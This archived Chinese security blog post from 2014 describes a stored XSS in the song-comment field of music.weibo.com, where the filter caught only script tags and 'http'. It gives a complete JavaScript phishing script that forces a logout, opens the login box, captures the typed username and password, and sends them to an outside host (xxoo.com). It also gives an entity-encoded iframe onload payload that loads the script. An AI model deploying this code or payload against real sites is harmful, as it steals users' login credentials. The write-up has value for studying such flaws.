---
title: 记一次 div 层钓鱼
author: Chu
blog_name: Chu's BLoG
blog_url: https://sh3ll.me/
source_url: https://sh3ll.me/posts/div-phishing
published_at: '2014-03-13'
archived_at: '2026-12-29'
category: 02-redteam-intranet
tags:
- Chu
- 网络安全
- 编程开发
summary: Chu 的博客
license: 版权归原作者所有
content_hash: sha256:5cb6c2f29062f529991b0fca04fb3defd86d544e14933eca76946019e1326c1e
---

> **原文标题**：记一次 div 层钓鱼
> **作者 / 博客**：Chu（[Chu's BLoG](https://sh3ll.me/)）
> **原文链接**：<https://sh3ll.me/posts/div-phishing>
> **发布日期**：2014-03-13 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

发布时间: 2014-03-13 20:27
更新时间: 2014-03-13 20:27

<http://music.weibo.com>

歌曲的歌评处过滤不严，只对 script 标签、http 进行了过滤，导致可通过标签的事件属性和编码进行绕过。 写了个 javascript 脚本进行 div 层钓鱼。
基本流程如下：

![](./images/01.webp)

js 代码：

```javascript
function fish () {
    if ($("a")[20].innerHTML=="\u9000\u51fa") { //判断是否登陆，若登陆则退出
        $.getScript("http://weibo.com/logout.php", function (data) {
            location.reload();
        });
    } else {
        $("a")[7].click();  //触发登陆框
        setTimeout("getpass()", 500);   //劫持登陆按钮
    };
};

function getpass () {   //劫持登陆按钮
    $(".W_btn_g").on("click", function () {
        var username = $(".W_input")[0].value;  //用户名
        var passwd = $(".W_input")[1].value;    //密码
        $.getScript("http://xxoo.com/weibo_fish.php?username="+username+"&password="+passwd);
        window.name = "ok"; //标记window.name ，防止重复
    });
};

if (window.name!="ok") {    //检测window.name
    fish();
};
```

通过 `<iframe onload="$.getScript('&#104;ttp://xxoo.com/weibo_fish.js')"></iframe>` XSS。

效果如下:

![](./images/02.webp)

![](./images/03.webp)
